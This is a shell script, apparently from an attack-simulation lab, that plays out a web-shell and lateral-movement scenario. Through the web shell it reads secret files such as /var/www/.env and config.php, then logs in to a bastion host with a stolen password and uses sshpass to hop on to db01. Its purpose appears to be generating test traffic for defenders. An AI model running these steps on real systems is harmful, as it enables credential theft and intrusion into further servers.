#!/bin/sh
# From the web shell on web01 to the other servers with a stolen password (T1505.003 then T1021.004).
STEP_TOTAL=3; . /lab/attacks/lib.sh
use_ip
shell=$(pick 1 uploads/cmd.php uploads/up.php shell.php)
step "Reading secrets through the web shell /$shell"
for c in $(pick "$(rand 2 3)" whoami cat+/var/www/.env id cat+config.php); do hit "/$shell?cmd=$c"; nap; done
step "Logging in to bastion with the stolen password"
break_in bastion true
step "Hopping from bastion to db01"
ssh_try bastion "$CREDS_USER" "$CREDS_PASS" \
  "sshpass -p '$CREDS_PASS' ssh $SSHOPT $CREDS_USER@db01 'hostname'" && say "bastion -> db01: logged in"
done_attack "lateral movement finished"
